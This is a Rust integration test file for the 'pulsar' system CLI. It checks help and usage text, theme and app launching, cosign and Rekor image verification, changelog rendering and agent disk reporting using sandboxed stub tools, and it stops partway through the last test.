//! The front's own tests: the binary run as a program, as tests/pulsar.bats
//! (and theme.bats and desktop-commands.bats) run the CLI, each case named
//! after the bats case it stands for. The PATH is a folder of stand-ins
//! and a folder of links to exactly the harmless tools the commands use,
//! never /usr/bin or /bin. jq, tmux and column are stand-ins
//! (tests/stand-in: the toolchain image has none of them), which know only
//! what the CLI asks of them; so are ssh and the other machine's pulsar
//! (ssh runs the far side here, in a home of its own); git is linked where
//! there is one, and the cases that need it say so and stop where there
//! isn't (the toolchain image has none); the bash CLI a command is handed
//! to is a stand-in that writes down what it was given. Every child runs with no
//! core dumps, and the commands that refuse root run as nobody (65534)
//! when the tests run as root.

use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::os::unix::process::CommandExt;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::sync::atomic::{AtomicU32, Ordering};
use std::time::{Duration, Instant};

const BIN: &str = env!("CARGO_BIN_EXE_pulsar");
const TMUX: &str = include_str!("stand-in/tmux");
const COLUMN: &str = include_str!("stand-in/column");
const SSH: &str = include_str!("stand-in/ssh");
const FAR: &str = include_str!("stand-in/far");

/// The harmless tools the commands and the stand-ins run.
const TOOLS: &[&str] = &[
    "sh", "bash", "cat", "sed", "tail", "head", "mkdir", "mv", "rm", "chmod", "mktemp", "basename", "dirname",
    "date", "sleep", "env", "id", "getent", "stat", "du", "nice", "ionice", "realpath", "awk", "od", "tr", "cut",
    "grep", "wc", "ln", "touch", "true", "false", "base64", "timeout", "ls", "python3", "git", "git-receive-pack",
    "git-upload-pack",
];

const MANIFEST: &str = r#"{
  "image": "pulsar",
  "variant": "vanilla",
  "release": "26.9.1",
  "version": "44.20260805.0",
  "changelog_url": "https://example.invalid/changelog.json"
}
"#;

static N: AtomicU32 = AtomicU32::new(0);

fn root() -> bool {
    unsafe { libc::geteuid() == 0 }
}

struct T {
    dir: PathBuf,
    as_user: bool,
    env: Vec<(String, String)>,
}

struct R {
    status: i32,
    out: String,
    err: String,
}

impl R {
    /// what bats' `run` puts in $output (stdout, then stderr)
    fn all(&self) -> String {
        format!("{}{}", self.out, self.err)
    }
}

fn write_exe(p: &Path, body: &str) {
    fs::write(p, body).unwrap();
    fs::set_permissions(p, fs::Permissions::from_mode(0o755)).unwrap();
}

fn find_tool(name: &str) -> Option<PathBuf> {
    ["/usr/bin", "/bin", "/usr/sbin", "/sbin"].iter().map(|d| Path::new(d).join(name)).find(|p| p.exists())
}

impl T {
    fn new() -> T {
        let dir = std::env::temp_dir().join(format!("pulsar-cli-test.{}.{}", std::process::id(), N.fetch_add(1, Ordering::SeqCst)));
        let _ = fs::remove_dir_all(&dir);
        for d in ["stub", "tools", "home", "tmux"] {
            fs::create_dir_all(dir.join(d)).unwrap();
        }
        fs::set_permissions(&dir, fs::Permissions::from_mode(0o755)).unwrap();
        for t in TOOLS {
            if let Some(p) = find_tool(t) {
                std::os::unix::fs::symlink(p, dir.join("tools").join(t)).unwrap();
            }
        }
        let t = T { dir, as_user: false, env: Vec::new() };
        t.stub("tmux", TMUX);
        t.stub("column", COLUMN);
        t.stub("notify-send", "#!/bin/sh\necho \"$*\" >> \"$NOTES\"\n");
        fs::write(t.p("manifest.json"), MANIFEST).unwrap();
        t
    }

    /// the commands that refuse root run as nobody
    fn user(mut self) -> T {
        self.as_user = root();
        self
    }

    fn p(&self, rel: &str) -> PathBuf {
        self.dir.join(rel)
    }

    fn s(&self, rel: &str) -> String {
        self.p(rel).to_string_lossy().into_owned()
    }

    fn stub(&self, name: &str, body: &str) {
        write_exe(&self.p("stub").join(name), body);
    }

    fn set(&mut self, k: &str, v: &str) {
        self.env.retain(|(a, _)| a != k);
        self.env.push((k.into(), v.into()));
    }

    fn read(&self, rel: &str) -> String {
        fs::read_to_string(self.p(rel)).unwrap_or_default()
    }

    /// nobody owns the test's folder, when the commands run as nobody
    fn own(&self) {
        if !self.as_user {
            return;
        }
        fn walk(p: &Path) {
            let c = std::ffi::CString::new(p.as_os_str().as_encoded_bytes()).unwrap();
            unsafe { libc::lchown(c.as_ptr(), 65534, 65534) };
            if p.is_dir() && !p.is_symlink() {
                for e in fs::read_dir(p).unwrap().flatten() {
                    if e.file_name() != "tools" {
                        walk(&e.path());
                    }
                }
            }
        }
        walk(&self.dir);
    }

    fn cmd<S: AsRef<std::ffi::OsStr>>(&self, prog: S, args: &[&str]) -> Command {
        self.own();
        let mut c = Command::new(prog);
        c.args(args).env_clear();
        c.env("PATH", format!("{}:{}", self.s("stub"), self.s("tools")));
        c.env("HOME", self.s("home"));
        c.env("LANG", "C.UTF-8");
        c.env("SH_LOG", self.s("sh.log"));
        c.env("NOTES", self.s("notes"));
        c.env("TMUX_STUB", self.s("tmux"));
        c.env("PULSAR_MANIFEST", self.s("manifest.json"));
        c.env("PULSAR_RELEASE_FILE", self.s("release"));
        for (k, v) in &self.env {
            c.env(k, v);
        }
        c.current_dir(&self.dir);
        let user = self.as_user;
        unsafe {
            c.pre_exec(move || {
                let none = libc::rlimit { rlim_cur: 0, rlim_max: 0 };
                libc::setrlimit(libc::RLIMIT_CORE, &none);
                if user {
                    if libc::setgroups(0, std::ptr::null()) != 0
                        || libc::setgid(65534) != 0
                        || libc::setuid(65534) != 0
                    {
                        return Err(std::io::Error::last_os_error());
                    }
                }
                Ok(())
            });
        }
        c
    }

    fn run(&self, args: &[&str]) -> R {
        let o = self.cmd(BIN, args).stdin(Stdio::null()).output().unwrap();
        R {
            status: o.status.code().unwrap_or(128 + std::os::unix::process::ExitStatusExt::signal(&o.status).unwrap_or(0)),
            out: String::from_utf8_lossy(&o.stdout).into_owned(),
            err: String::from_utf8_lossy(&o.stderr).into_owned(),
        }
    }

    fn sh_log(&self) -> String {
        self.read("sh.log")
    }

    /// until `job list --json` says the first job is done
    fn wait_done(&self, name: &str) {
        let t0 = Instant::now();
        while t0.elapsed() < Duration::from_secs(10) {
            let r = self.run(&["job", "list", "--json"]);
            if r.out.contains(&format!("\"name\":\"{name}\",\"state\":\"done\"")) {
                return;
            }
            std::thread::sleep(Duration::from_millis(100));
        }
        panic!("{name} never ended: {}", self.run(&["job", "list", "--json"]).all());
    }
}

impl Drop for T {
    fn drop(&mut self) {
        // the jobs' processes, if a test left one running
        if let Ok(rd) = fs::read_dir(self.p("tmux")) {
            for d in rd.flatten() {
                if let Ok(files) = fs::read_dir(d.path()) {
                    for f in files.flatten() {
                        if f.path().extension().map_or(false, |e| e == "pid") {
                            if let Ok(pid) = fs::read_to_string(f.path()).unwrap_or_default().trim().parse::<i32>() {
                                unsafe { libc::killpg(pid, libc::SIGKILL) };
                            }
                        }
                    }
                }
            }
        }
        let _ = fs::remove_dir_all(&self.dir);
    }
}

// ---------------------------------------------------------------------------
// the front: the command line, help, version, and what goes to bash
// ---------------------------------------------------------------------------

#[test]
fn runs_and_reports_a_version() {
    let t = T::new();
    let r = t.run(&["--version"]);
    assert_eq!(r.status, 0);
    assert_eq!(r.out, "pulsar dev\n");
    fs::write(t.p("release"), "26.12.1\n\n").unwrap();
    assert_eq!(t.run(&["-V"]).out, "pulsar 26.12.1\n");
}

#[test]
fn bare_help_prints_the_top_level_usage() {
    let t = T::new();
    let r = t.run(&["--help"]);
    assert_eq!(r.status, 0);
    assert!(r.out.contains("pulsar manifest") && r.out.contains("pulsar doctor"));
    assert!(r.out.starts_with("pulsar: manage a Pulsar system\n\nHealth\n"));
    assert!(r.out.ends_with("  --version, --help        pulsar help <command> for one command\n"));
    assert_eq!(t.run(&["-h"]).out, r.out);
    assert_eq!(t.run(&["help"]).out, r.out);
}

#[test]
fn help_after_a_subcommand_belongs_to_that_subcommand() {
    // agent attach's --help is its own usage (as a user: it refuses root first)
    let t = T::new().user();
    let r = t.run(&["agent", "attach", "--help"]);
    assert_eq!((r.status, r.out.as_str()), (0, "usage: pulsar agent attach [<session>]\n"));
    // a ported one answers itself
    let r = t.run(&["job", "--help"]);
    assert!(r.out.starts_with("usage: pulsar job run"), "{}", r.all());
    assert!(!r.out.contains("pulsar rollback"));
}

#[test]
fn unknown_command_fails_and_does_not_look_like_success() {
    let t = T::new();
    let r = t.run(&["definitely-not-a-command"]);
    assert_eq!(r.status, 1);
    assert!(r.err.ends_with("pulsar: unknown command: definitely-not-a-command\n"), "{}", r.err);
    assert!(r.err.starts_with("pulsar: manage a Pulsar system"));
    // --json is refused first, as main() refuses it
    let r = t.run(&["--json", "bogus"]);
    assert_eq!(r.err, "pulsar: 'bogus' has no --json output\n");
    let r = t.run(&["bogus"]);
    assert!(r.err.ends_with("pulsar: unknown command: bogus\n"), "{}", r.err);
}

#[test]
fn version_answers_only_before_a_command_after_one_its_an_argument() {
    let t = T::new().user();
    assert!(t.run(&["--version"]).out.starts_with("pulsar "));
    assert!(t.run(&["-V"]).out.starts_with("pulsar "));
    // after a command it is that command's: attach's refusal of an option
    let r = t.run(&["agent", "attach", "--version"]);
    assert_eq!((r.status, r.err.as_str()), (1, "pulsar: usage: pulsar agent attach [<session>]\n"));
    // and agent send's text: a message that reads "--version"
    let r = t.run(&["agent", "send", "--version"]);
    assert_eq!((r.status, r.out.as_str()), (1, ""));
}

#[test]
fn commands_that_take_no_arguments_still_answer_help() {
    let t = T::new();
    // doctor answers its own; sbom and changelog are the front's, through usage_for
    assert!(t.run(&["doctor", "--help"]).out.starts_with("usage: pulsar doctor [check...]"));
    let r = t.run(&["sbom", "--help"]);
    assert_eq!(r.out, "  pulsar sbom              this system's packages as SPDX 2.3\n");
    let r = t.run(&["changelog", "-h"]);
    assert_eq!(
        r.out,
        "  pulsar changelog         packages upgraded, added and removed in the latest\n                           published image\n"
    );
    let r = t.run(&["sbom", "extra", "words"]);
    assert_eq!((r.status, r.err.as_str()), (1, "pulsar: 'sbom' takes no arguments (got: extra words)\n"));
}

#[test]
fn help_lists_report_and_agent() {
    let t = T::new();
    let r = t.run(&["--help"]);
    for v in ["pulsar report", "pulsar agent", "pulsar theme <command>", "pulsar job"] {
        assert!(r.out.contains(v), "{v}");
    }
    // help <command> is that command's --help
    let r = t.run(&["help", "verify"]);
    assert_eq!(r.out, "usage: pulsar verify [--allow-pre-rekor]\n");
    let r = t.run(&["help", "a", "b"]);
    assert_eq!(r.err, "pulsar: usage: pulsar help [command]\n");
}

#[test]
fn a_command_the_front_does_not_know_is_its_own_error_never_handed_on() {
    let mut t = T::new();
    t.set("JSON", "x");
    // the usage, then the error, word for word as cli/pulsar's main() had them
    let r = t.run(&["nosuch", "--", "--version"]);
    assert_eq!(r.status, 1);
    assert!(r.err.starts_with("pulsar: manage a Pulsar system\n"), "{}", r.err);
    assert!(r.err.ends_with("  --version, --help        pulsar help <command> for one command\npulsar: unknown command: nosuch\n"), "{}", r.err);
    // an agent subcommand: agents.sh's words, after no usage
    let r = t.run(&["agent", "frob", "--", "--json"]);
    assert_eq!((r.status, r.out.as_str(), r.err.as_str()), (1, "", "pulsar: unknown agent command: frob (see: pulsar agent --help)\n"));
}

#[test]
fn doctor_our_own_cli_first_on_path_is_ok() {
    // doctor's cli check looks for this line, whole, in /usr/bin/pulsar
    let bin = fs::read(BIN).unwrap();
    let mark = b"\n# pulsar -- the front door to a Pulsar system.\n";
    assert!(bin.windows(mark.len()).any(|w| w == mark));
}

// ---------------------------------------------------------------------------
// desktop.sh: theme and screen
// ---------------------------------------------------------------------------

fn engine(t: &mut T) {
    t.stub("engine", "#!/bin/sh\nprintf '%s|' \"$@\"\n");
    let e = t.s("stub/engine");
    t.set("PULSAR_THEME_ENGINE", &e);
}

#[test]
fn theme_with_no_command_prints_its_usage() {
    let mut t = T::new();
    t.set("PULSAR_THEME_ENGINE", "/nonexistent");
    let r = t.run(&["theme"]);
    assert_eq!(r.status, 0);
    assert!(r.out.starts_with("usage: pulsar theme <command>\n") && r.out.contains("revert"));
    assert!(r.out.ends_with("~/.local/share/pulsar/themes.\n"));
}

#[test]
fn theme_passes_arguments_through_untouched_json_included() {
    let mut t = T::new();
    engine(&mut t);
    let r = t.run(&["theme", "restart-apps", "--json"]);
    assert_eq!((r.status, r.out.as_str()), (0, "restart-apps|--json|"));
}

#[test]
fn theme_set_passes_the_theme_and_flags_through() {
    let mut t = T::new();
    engine(&mut t);
    let r = t.run(&["theme", "set", "gruvbox", "--variant", "light", "--no-restart"]);
    assert_eq!((r.status, r.out.as_str()), (0, "set|gruvbox|--variant|light|--no-restart|"));
}

#[test]
fn theme_help_is_the_verbs_usage_not_the_top_level_one() {
    let mut t = T::new();
    engine(&mut t);
    for h in ["--help", "-h", "help"] {
        let r = t.run(&["theme", h]);
        assert!(r.out.starts_with("usage: pulsar theme"), "{h}");
    }
}

#[test]
fn theme_fails_cleanly_when_the_engine_is_missing() {
    let mut t = T::new();
    t.set("PULSAR_THEME_ENGINE", "/nonexistent/pulsar-theme");
    let r = t.run(&["theme", "list"]);
    assert_eq!(r.status, 1);
    assert_eq!(r.err, "pulsar: theme engine not found at /nonexistent/pulsar-theme\n");
}

#[test]
fn top_level_usage_mentions_the_theme_verb() {
    assert!(T::new().run(&["--help"]).out.contains("pulsar theme <command>"));
}

#[test]
fn theme_is_found_after_global_flags_too_and_json_before_it_reaches_the_engine() {
    let mut t = T::new();
    engine(&mut t);
    assert_eq!(t.run(&["--json", "theme", "current"]).out, "current|--json|");
    assert_eq!(t.run(&["--no-logo", "theme", "set", "nord", "--json"]).out, "set|nord|--json|");
    assert_eq!(t.run(&["theme", "list"]).out, "list|");
}

#[test]
fn pulsar_screen_hands_text_qr_to_the_tool_and_nothing_else() {
    let mut t = T::new();
    t.stub("tool", "#!/bin/sh\necho \"tool $*\"\n");
    let tool = t.s("stub/tool");
    t.set("PULSAR_SCREEN_TOOL", &tool);
    assert_eq!(t.run(&["screen", "qr"]).out, "tool qr\n");
    let r = t.run(&["screen", "text", "extra"]);
    assert_ne!(r.status, 0);
    let r = t.run(&["screen", "ocr"]);
    assert_ne!(r.status, 0);
    assert!(r.all().contains("usage: pulsar screen text | qr"));
    assert!(t.run(&["screen"]).out.starts_with("usage: pulsar screen text    pick an area"));
    assert_eq!(t.run(&["--json", "screen", "qr"]).err, "pulsar: 'screen' has no --json output\n");
}

#[test]
fn open_starts_one_of_pulsars_apps_as_a_unit_of_the_users() {
    let mut t = T::new().user();
    t.stub("systemd-run", "#!/bin/sh\necho \"systemd-run $*\"\n");
    t.stub("systemctl", "#!/bin/sh\necho \"systemctl $*\" >&2\nexit ${SESSION:-0}\n");
    let asked = "systemctl --user is-active --quiet graphical-session.target\n";
    for app in ["pulsar-settings", "pulsar-agents", "pulsar-theme-picker", "pulsar-menu", "pulsar-welcome"] {
        t.stub(app, "#!/bin/sh\nexit 0\n");
    }
    let apps = t.s("stub");
    t.set("PULSAR_APPS", &apps);
    let ran = |app: &str, rest: &str| format!("systemd-run --user --collect --quiet -- {apps}/{app}{rest}\n");
    let r = t.run(&["open", "settings"]);
    assert_eq!((r.out.as_str(), r.err.as_str()), (ran("pulsar-settings", "").as_str(), asked));
    for page in ["appearance", "updates", "agents"] {
        assert_eq!(t.run(&["open", "settings", page]).out, ran("pulsar-settings", &format!(" {page}")));
    }
    assert_eq!(t.run(&["open", "agents"]).out, ran("pulsar-agents", ""));
    assert_eq!(t.run(&["open", "agents", "work"]).out, ran("pulsar-agents", " work"));
    assert_eq!(t.run(&["open", "agents", "--new"]).out, ran("pulsar-agents", " --new"));
    assert_eq!(t.run(&["open", "themes"]).out, ran("pulsar-theme-picker", ""));
    assert_eq!(t.run(&["open", "commands"]).out, ran("pulsar-menu", ""));
    assert_eq!(t.run(&["open", "welcome"]).out, ran("pulsar-welcome", ""));
    assert_eq!(t.run(&["open", "whats-new"]).out, ran("pulsar-welcome", " --whats-new"));
    // an app or a page there isn't, or a word too many, starts nothing
    let bad: [(&[&str], &str); 7] = [
        (&["open", "sound"], "pulsar open settings | agents | themes | commands | welcome | whats-new"),
        (&["open", "settings", "sound"], "pulsar open settings [appearance | updates | agents]"),
        (&["open", "settings", "updates", "x"], "pulsar open settings [appearance | updates | agents]"),
        (&["open", "agents", "--old"], "pulsar open agents [<session> | --new]"),
        (&["open", "themes", "nord"], "pulsar open themes"),
        (&["open", "welcome", "--whats-new"], "pulsar open welcome"),
        (&["open", "whats-new", "x"], "pulsar open whats-new"),
    ];
    for (args, usage) in bad {
        let r = t.run(args);
        assert_eq!((r.status, r.out.as_str(), r.err.as_str()), (1, "", format!("pulsar: usage: {usage}\n").as_str()), "{args:?}");
    }
    assert_eq!(t.run(&["--json", "open", "settings"]).err, "pulsar: 'open' has no --json output\n");
    for help in [&["open"][..], &["open", "--help"]] {
        let r = t.run(help);
        assert_eq!(r.status, 0);
        assert!(r.out.starts_with("usage: pulsar open <app>\n\n  settings [page]"), "{}", r.out);
    }
    assert!(t.run(&["help", "open"]).out.starts_with("usage: pulsar open <app>\n"));
    assert!(t.run(&["--help"]).out.contains("\n  pulsar open <app>        open one of Pulsar's apps: settings [page] |\n"));
    // no desktop session: nothing is started
    t.set("SESSION", "3");
    let r = t.run(&["open", "settings"]);
    assert_eq!((r.status, r.out.as_str()), (1, ""));
    assert_eq!(r.err, format!("{asked}pulsar: there is no desktop session to open it in\n"));
    t.set("SESSION", "0");
    // an app that isn't there is named
    std::fs::remove_file(format!("{apps}/pulsar-menu")).unwrap();
    let r = t.run(&["open", "commands"]);
    assert_eq!((r.status, r.out.as_str()), (1, ""));
    assert_eq!(r.err, format!("pulsar: not found: {apps}/pulsar-menu\n"));
}

// ---------------------------------------------------------------------------
// image.sh: verify, changelog, sbom
// ---------------------------------------------------------------------------

fn fake_verify_env(t: &mut T) {
    t.stub(
        "rpm-ostree",
        "#!/bin/sh\necho '{\"deployments\":[{\"booted\":true,\"container-image-reference\":\"ostree-unverified-registry:ghcr.io/x/pulsar-nvidia:latest\",\"container-image-reference-digest\":\"sha256:abc\"}]}'\n",
    );
    t.stub(
        "cosign",
        r#"#!/bin/sh
echo "$*" >> "$COSIGN_LOG"
bare='{"Base64Signature":"c2ln","Payload":"e30=","Cert":null,"Chain":null,"Bundle":null,"RFC3161Timestamp":null}'
bundled='{"Base64Signature":"c2ln","Payload":"e30=","Cert":null,"Chain":null,"Bundle":{"SignedEntryTimestamp":"c2V0","Payload":{"body":"e30=","integratedTime":1759500000,"logIndex":1,"logID":"x"}},"RFC3161Timestamp":null}'
critical='"critical":{"identity":{"docker-reference":"ghcr.io/x/pulsar-nvidia"},"image":{"docker-manifest-digest":"sha256:abc"},"type":"cosign container image signature"}'
case "$1" in
download)
    [ "${COSIGN_DOWNLOAD:-ok}" = ok ] || { echo "Error: GET https://ghcr.io: connection refused" >&2; exit 1; }
    case "${COSIGN_BUNDLE:-none}" in
        none) echo "$bare" ;;
        other) echo "$bundled"; echo "$bare" ;;
        *) echo "$bundled" ;;
    esac
    exit 0 ;;
esac
case "$*" in
*insecure-ignore-tlog*)
    [ "$COSIGN_OK" = logged ] || [ "$COSIGN_OK" = key ] || exit 1
    case "${COSIGN_BUNDLE:-none}" in
        none|unreported) echo "[{${critical},\"optional\":null}]" ;;
        *) echo "[{${critical},\"optional\":{\"Bundle\":{\"SignedEntryTimestamp\":\"c2V0\"}}}]" ;;
    esac ;;
*) [ "$COSIGN_OK" = logged ] ;;
esac
"#,
    );
    let (log, key) = (t.s("cosign.log"), t.s("pulsar.pub"));
    t.set("COSIGN_LOG", &log);
    t.set("PULSAR_COSIGN_KEY", &key);
    fs::write(t.p("pulsar.pub"), "key\n").unwrap();
}

#[test]
fn verify_checks_the_booted_digest_not_a_tag_against_the_shipped_key() {
    let mut t = T::new();
    fake_verify_env(&mut t);
    t.set("COSIGN_OK", "logged");
    let r = t.run(&["verify"]);
    assert_eq!(r.status, 0, "{}", r.all());
    let key = t.s("pulsar.pub");
    assert_eq!(
        r.out,
        format!("cosign verify --key {key} ghcr.io/x/pulsar-nvidia@sha256:abc\nsigned with the release key, and the signature is logged in Rekor\n")
    );
    assert!(t.read("cosign.log").contains(&format!("--key {key} ghcr.io/x/pulsar-nvidia@sha256:abc")));
}

#[test]
fn verify_fails_a_signature_with_no_rekor_entry_allow_pre_rekor_passes_one_from_before_rekor_logging_and_says_so() {
    let mut t = T::new();
    fake_verify_env(&mut t);
    t.set("COSIGN_OK", "key");
    let r = t.run(&["verify"]);
    assert_eq!(r.status, 1);
    assert!(r.err.contains("no Rekor entry for it verifies") && r.err.contains("--allow-pre-rekor"), "{}", r.err);
    let r = t.run(&["verify", "--allow-pre-rekor"]);
    assert_eq!(r.status, 0, "{}", r.all());
    assert!(r.out.contains("not verified in Rekor"));
    assert!(t.read("cosign.log").contains("download signature ghcr.io/x/pulsar-nvidia@sha256:abc"));
    let r = t.run(&["verify", "--bogus"]);
    assert_eq!((r.status, r.err.as_str()), (1, "pulsar: usage: pulsar verify [--allow-pre-rekor]\n"));
}

fn verify_fails(bundle: &str, download: &str, want: &str) {
    let mut t = T::new();
    fake_verify_env(&mut t);
    t.set("COSIGN_OK", "key");
    t.set("COSIGN_BUNDLE", bundle);
    t.set("COSIGN_DOWNLOAD", download);
    let r = t.run(&["verify", "--allow-pre-rekor"]);
    assert_eq!(r.status, 1, "{}", r.all());
    assert!(r.err.contains(want), "{}", r.err);
    assert!(!r.out.contains("not verified in Rekor"));
}

#[test]
fn verify_fails_a_key_signed_signature_whose_rekor_bundle_does_not_verify() {
    verify_fails("all", "ok", "its Rekor entry does not verify");
}

#[test]
fn verify_fails_when_only_another_signature_on_the_image_lacks_a_bundle() {
    verify_fails("other", "ok", "its Rekor entry does not verify");
}

#[test]
fn verify_fails_when_the_download_shows_a_bundle_verify_did_not_report() {
    verify_fails("unreported", "ok", "its Rekor entry does not verify");
}

#[test]
fn verify_fails_not_passes_when_it_cannot_download_the_signatures() {
    verify_fails("none", "fail", "could not download the signatures");
}

#[test]
fn verify_fails_an_image_no_signature_verifies() {
    let mut t = T::new();
    fake_verify_env(&mut t);
    t.set("COSIGN_OK", "none");
    let r = t.run(&["verify"]);
    assert_eq!(r.status, 1);
    assert!(r.err.contains("no signature"), "{}", r.err);
}

/// a curl that serves file:// urls, as curl -fsSL does
fn changelog_env(t: &mut T, json: &str) {
    t.stub("curl", "#!/bin/sh\n[ \"$1\" = -fsSL ] || exit 2\ncase \"$2\" in file://*) cat \"${2#file://}\" ;; *) exit 6 ;; esac\n");
    fs::write(t.p("cl.json"), json).unwrap();
    let m = MANIFEST.replace("https://example.invalid/changelog.json", &format!("file://{}", t.s("cl.json")));
    fs::write(t.p("manifest.json"), m).unwrap();
}

#[test]
fn changelog_without_a_url_in_the_manifest_fails_cleanly() {
    let t = T::new();
    fs::write(t.p("manifest.json"), "{\"image\":\"pulsar\"}\n").unwrap();
    let r = t.run(&["changelog"]);
    assert_eq!(r.status, 1);
    assert_eq!(r.err, format!("pulsar: this image records no changelog_url; see {}\n", t.s("manifest.json")));
}

#[test]
fn changelog_says_when_nvidia_was_held_back() {
    let mut t = T::new();
    changelog_env(
        &mut t,
        r#"{"generated":"2026-11-12T03:00:00Z","to":{"ref":"ghcr.io/x/pulsar@sha256:vvv","digest":"sha256:vvv"},"summary":{"upgraded":0,"added":0,"removed":0},"held":{"nvidia":"the nvidia image did not build"}}"#,
    );
    let r = t.run(&["changelog"]);
    assert_eq!(r.status, 0, "{}", r.all());
    assert_eq!(
        r.out,
        "0 upgraded · 0 added · 0 removed\ngenerated 2026-11-12T03:00:00Z\nNVIDIA held back: the nvidia image did not build; NVIDIA machines stay on the previous build\n\n"
    );
    // --json is the document as served
    let r = t.run(&["changelog", "--json"]);
    assert!(r.out.starts_with("{\"generated\":") && r.out.ends_with("}\n"));
}

#[test]
fn changelog_renders_a_baseline_as_a_baseline_not_as_zero_changes() {
    let mut t = T::new();
    changelog_env(&mut t, r#"{"baseline":true,"generated":"2026-08-05T00:00:00Z"}"#);
    let r = t.run(&["changelog"]);
    assert_eq!(r.status, 0);
    assert_eq!(r.out, "first build, nothing to compare against yet\ngenerated 2026-08-05T00:00:00Z\n");
}

#[test]
fn changelog_marks_a_downgrade_instead_of_blending_it_into_upgrades() {
    let mut t = T::new();
    changelog_env(
        &mut t,
        r#"{"generated":"2026-08-05T00:00:00Z",
 "summary":{"added":0,"removed":0,"upgraded":1,"downgraded":1,"changed":0},
 "changed":[{"name":"up","from":"1","to":"2","direction":"upgraded"},
            {"name":"down","from":"2","to":"1","direction":"downgraded"}],
 "added":[],"removed":[]}"#,
    );
    let r = t.run(&["changelog"]);
    assert_eq!(r.status, 0);
    assert!(r.out.starts_with("1 upgraded · 0 added · 0 removed · 1 downgraded\n"), "{}", r.out);
    assert!(r.out.contains("  ~ up  1 → 2\n") && r.out.contains("  ! down  2 → 1\n"), "{}", r.out);
}

#[test]
fn changelog_dies_cleanly_when_the_url_serves_something_else() {
    let mut t = T::new();
    changelog_env(&mut t, "this is a captive portal, honest");
    let r = t.run(&["changelog"]);
    assert_eq!(r.status, 1);
    assert!(r.err.ends_with(&format!("pulsar: the response from file://{} is not a changelog\n", t.s("cl.json"))), "{}", r.err);
}

#[test]
fn pulsar_sbom_runs_the_generator_the_image_installs_on_the_running_system() {
    let mut t = T::new();
    t.stub("rpm-sbom", "#!/bin/sh\necho \"args=$*\"\nexit 3\n");
    let gen = t.s("stub/rpm-sbom");
    t.set("PULSAR_SBOM_TOOL", &gen);
    let r = t.run(&["sbom"]);
    // its output, and its exit status as the CLI's
    assert_eq!((r.status, r.out.as_str()), (3, "args=--local\n"));
    // one that is there but can't be run is said to be missing
    fs::set_permissions(t.p("stub/rpm-sbom"), fs::Permissions::from_mode(0o644)).unwrap();
    let r = t.run(&["sbom"]);
    assert_eq!(r.status, 1);
    assert_eq!(r.err, format!("pulsar: sbom generator missing at {gen}\n"));
}

// ---------------------------------------------------------------------------
// disk.sh: agent disk
// ---------------------------------------------------------------------------

fn disk_env(t: &mut T) {
    let (tmp, cache, scratch) = (t.s("vartmp"), t.s("home/.cache"), t.s("vartmp/pulsar-agents"));
    t.set("PULSAR_DISK_MIN", "1000");
    t.set("PULSAR_DISK_TMP", &tmp);
    t.set("XDG_CACHE_HOME", &cache);
    t.set("PULSAR_AGENT_SCRATCH", &scratch);
    t.set("PULSAR_NVIDIA_PARAMS", "/nonexistent");
    // free space, as df -B1 --output=avail prints it
    t.stub("df", "#!/bin/sh\nprintf '      Avail\\n123456789012\\n'\n");
    for d in ["vartmp/vm", "home/.cache/browsers", "home/.cache/tiny", "vartmp/pulsar-agents/s1", "vartmp/pulsar-agents/s2"] {
        fs::create_dir_all(t.p(d)).unwrap();
    }
    fs::write(t.p("vartmp/vm/disk.qcow2"), vec![0u8; 5000]).unwrap();
    fs::write(t.p("home/.cache/browsers/chrome"), vec![0u8; 3000]).unwrap();
    fs::write(t.p("home/.cache/tiny/x"), vec![0u8; 10]).unwrap();
    fs::write(t.p("vartmp/pulsar-agents/s1/build.tar"), vec![0u8; 2000]).unwrap();
    fs::write(t.p("elsewhere"), vec![0u8; 4000]).unwrap();
    std::os::unix::fs::symlink(t.p("elsewhere"), t.p("vartmp/link")).unwrap();
    // du -sb as it counts these: the files' bytes (a folder's own size left out)
    t.stub(
        "du",
        "#!/usr/bin/python3 -I\nimport os, sys\na = [x for x in sys.argv[1:] if x not in ('-sb', '-sh', '--')]\np = a[0]\nif not os.path.exists(p):\n    sys.stderr.write(\"du: cannot access '%s': No such file or directory\\n\" % p); sys.exit(1)\nn = os.path.getsize(p) if os.path.isfile(p) else sum(os.path.getsize(os.path.join(d, f)) for d, _, fs in os.walk(p) for f in fs)\nprint('%d\\t%s' % (n, p))\n",
    );
}

#[test]
fn agent_disk_free_space_and_the_big_things_in_var_tmp_cache_and_the_sessions_scratch_biggest_first() {
    let mut t = T::new().user();
    disk_env(&mut t);
    let r = t.run(&["agent", "disk", "--json"]);
    assert_eq!(r.status, 0, "{}", r.all());
    let tmp = t.s("vartmp");
    let mtime = |p: &str| std::os::unix::fs::MetadataExt::mtime(&fs::metadata(p).unwrap());
    let want = format!(
        "{{\"free\":123456789012,\"suspend_need\":null,\"suspend_path\":null,\"items\":[{{\"kind\":\"tmp\",\"path\":\"{tmp}/vm\",\"bytes\":5000,\"modified\":{}}},{{\"kind\":\"cache\",\"path\":\"{c}/browsers\",\"bytes\":3000,\"modified\":{}}},{{\"kind\":\"session\",\"path\":\"{tmp}/pulsar-agents/s1\",\"bytes\":2000,\"modified\":{},\"session\":\"s1\"}},{{\"kind\":\"session\",\"path\":\"{tmp}/pulsar-agents/s2\",\"bytes\":0,\"modified\":{},\"session\":\"s2\"}}]}}\n",
        mtime(&format!("{tmp}/vm")),
        mtime(&t.s("home/.cache/browsers")),
        mtime(&format!("{tmp}/pulsar-agents/s1")),
        mtime(&format!("{tmp}/pulsar-agents/s2")),
        c = t.s("home/.cache"),
    );
    assert_eq!(r.out, want);
    let r = t.run(&["agent", "disk"]);
    assert_eq!(r.status, 0, "{}", r.all());
    let lines: Vec<&str> = r.out.lines().collect();
    assert_eq!(lines[0], "123 GB free");
    assert_eq!(lines[1], format!("  5.0 KB  {tmp}/vm"));
    assert_eq!(lines[2], "  3.0 KB  ~/.cache/browsers");
    assert_eq!(lines[3], format!("  2.0 KB  {tmp}/pulsar-agents/s1"));
    assert_eq!(lines[4], format!("     0 B  {tmp}/pulsar-agents/s2"));
    // free space it can't read is null, not a failure
    t.stub("df", "#!/bin/sh\nexit 1\n");
    let r = t.run(&["agent", "disk", "--json"]);
    assert_eq!(r.status, 0, "{}", r.all());
    assert!(r.out.starts_with("{\"free\":null,"), "{}", r.out);
    // suspend's room, from the driver's parameters and nvidia-smi
    fs::write(t.p("params"), "PreserveVideoMemoryAllocations: 1\nTemporaryFilePath: \"/var/lib/systemd/sleep\"\n").unwrap();
    t.set("PULSAR_NVIDIA_PARAMS", &t.s("params"));
